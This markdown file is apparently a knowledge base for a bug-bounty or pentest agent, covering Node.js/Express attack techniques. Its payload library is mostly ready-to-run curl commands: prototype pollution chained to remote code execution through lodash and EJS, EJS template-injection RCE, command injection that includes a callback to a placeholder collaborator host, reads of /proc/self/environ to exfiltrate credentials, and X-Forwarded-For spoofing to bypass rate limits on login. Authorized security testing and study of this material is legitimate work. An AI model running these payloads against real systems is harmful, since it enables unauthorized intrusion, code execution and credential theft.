# Node.js / Express — tech-stack vuln knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Fingerprinting

**Strong indicators:**
- `/package.json` exposed and contains an `express` dependency
- `/.node_repl_history` present (Node REPL history leak — may contain commands/secrets)
- `X-Powered-By: Express` header (often stripped via `helmet` — absence is NOT conclusive against Node)
- Error stack contains `at Layer.handle` or `Express`

**Weak/noisy alone:** generic `/api`, generic `/health`/`/status`.

Also applies cross-stack: if a site uses **AngularJS** client-side (common pairing with a Node/Express backend), test `{{7*7}}` in any reflected field — `49` rendering confirms AngularJS Client-Side Template Injection (CSTI), independent of the backend stack. Tooling: `tijme/angularjs-csti-scanner`.

## Testing Checklist

1. Fingerprint via `package.json` exposure and `X-Powered-By` header.
2. Check `/.node_repl_history`, `/Jakefile.js`, `/ecosystem.config.js`, `/server.js`, `/app.js` for accidental static-file exposure.
3. Test every JSON-body-accepting endpoint for prototype pollution (`__proto__`, `constructor.prototype`) — both JSON body and `qs`-parsed query string.
4. If pollution is confirmed, chase a dangerous sink: `child_process`, `vm.runInNewContext`, EJS/Pug template options (`outputFunctionName`, `escapeXML`).
5. Test `X-Forwarded-For`/`X-Real-IP` spoofing if `trust proxy` looks enabled — try bypassing IP allowlists and rate limits with `127.0.0.1` / internal ranges / rotating fake IPs.
6. Test any template-rendering endpoint for EJS/Pug/Handlebars SSTI.
7. Test any "ping"/"convert"/"exec"/"scan"-shaped endpoint for `child_process` command injection.
8. If an LFI primitive exists, pull `/proc/self/environ` for env-var/cloud-credential exfil.

## Technique / Payload Library

**Prototype pollution detection:**
```bash
curl -s -X POST https://$TARGET/api/merge -H "Content-Type: application/json" -d '{"__proto__": {"polluted": "yes"}}'
curl -s -X POST https://$TARGET/api/settings -H "Content-Type: application/json" -d '{"constructor": {"prototype": {"isAdmin": true}}}'
curl -s "https://$TARGET/api/search?__proto__[polluted]=yes&query=test"          # qs-library query-string vector
curl -s "https://$TARGET/api/me" | grep -i "polluted\|isAdmin\|admin"            # confirm pollution persisted
```

**Prototype pollution → RCE sinks:**
```bash
# lodash template pollution (CVE-2021-23337)
curl -s -X POST https://$TARGET/api/render -H "Content-Type: application/json" \
  -d '{"__proto__": {"sourceURL": "\nreturn process.mainModule.require(\"child_process\").execSync(\"id\").toString()//"}}'
# EJS options pollution
curl -s -X POST https://$TARGET/api/template -H "Content-Type: application/json" \
  -d '{"__proto__": {"outputFunctionName": "x;process.mainModule.require(\"child_process\").execSync(\"curl COLLAB_HOST/pp-rce\");x"}}'
```

**Express trust-proxy abuse:**
```bash
curl -s -X POST https://$TARGET/api/admin/action -H "X-Forwarded-For: 127.0.0.1" -H "Content-Type: application/json" -d '{"action":"test"}'
for i in $(seq 1 50); do curl -s https://$TARGET/api/login -H "X-Forwarded-For: 1.2.3.$i" -d '{"email":"admin@test.com","password":"wrong"}' -o /dev/null -w "$i: %{http_code}\n"; done
```

**Template engine SSTI:**
```bash
# EJS -- <%= 7*7 %> -> 49 confirms
curl -s -X POST https://$TARGET/api/render -H "Content-Type: application/json" -d '{"template": "<%= 7*7 %>"}'
# EJS RCE
curl -s -X POST https://$TARGET/api/render -H "Content-Type: application/json" \
  -d '{"template": "<%= process.mainModule.require(\"child_process\").execSync(\"id\").toString() %>"}'
```

**child_process injection:**
```bash
curl -s "https://$TARGET/api/ping?host=127.0.0.1;id"
curl -s "https://$TARGET/api/dns?host=\$(curl+COLLAB_HOST/dns-ci).example.com"
```

**`/proc/self/environ` exfil (via any LFI primitive):**
```bash
curl -s "https://$TARGET/api/file?path=/proc/self/environ"
curl -s "https://$TARGET/api/read?file=../../../../proc/self/environ"
```

## Known CVEs (high-signal sample)

- **CVE-2018-7160** — Node inspector (6.x+) DNS-rebinding attack → remote debugger access. CVSS 8.8.
- **CVE-2022-32212** — OS command injection via `IsAllowedHost` validation gap in Node's DNS handling, Node < 14.20.0/16.20.0/18.5.0. CVSS 8.1.
- **CVE-2023-23919** — crypto DoS, Node < 19.2.0/18.14.1/16.19.1/14.21.3. CVSS 7.5.
- **CVE-2021-23337** — lodash template pollution → RCE (a common sink for prototype-pollution chains above).

## Known False-Positive Patterns

- `package.json` 404 does not disprove Node — many deployments deliberately hide it.
- `X-Powered-By` absence is not conclusive — `helmet` strips it by default on hardened apps.
- Generic `/api` routes are not Node-specific; don't over-attribute.
- A key "appearing" in a response is not pollution confirmed unless it demonstrably came from YOUR injected value and not an echoed request parameter.

## Evidence Requirements

- Prototype pollution: the polluted key appears in a *subsequent, unrelated* request's response — not just reflected in the same request.
- RCE chain: OOB callback received with a unique per-test marker, or literal command output in the response.
- Trust-proxy bypass: side-by-side request pair showing the spoofed-IP request succeeding where the real-IP request is blocked/rate-limited.

## Related Writeups

- `writeups/processed/authentication-bypass-authentication-bypass-in-nodejs-application.md` — index stub only (title + tags `authentication-bypass`, source `devanshbatham-awesome-bugbounty-writeups`); body not extracted, no further detail available.
- `writeups/processed/remote-code-execution-paypal-node.js-code-injection-rce.md` — index stub only (title + tags `remote-code-execution`, source `ngalongc-bug-bounty-reference`); body not extracted. Worth re-fetching the original source during a future `/update` pass if Node.js RCE chains become a priority.

## Sources

- skills2: `hunt-nodejs/SKILL.md`, `enriched-security-skills/nodejs-express/SKILL.md`
- `cve-knowledge/references/CVE-2018-7160.md`, `CVE-2022-32212.md`, `CVE-2023-23919.md`
- `hackerone-knowledge/references/report-taxonomy.md`

Cross-refs: `memory/targets/ssti.md`, `memory/targets/rce.md`, `memory/targets/lfi.md`.
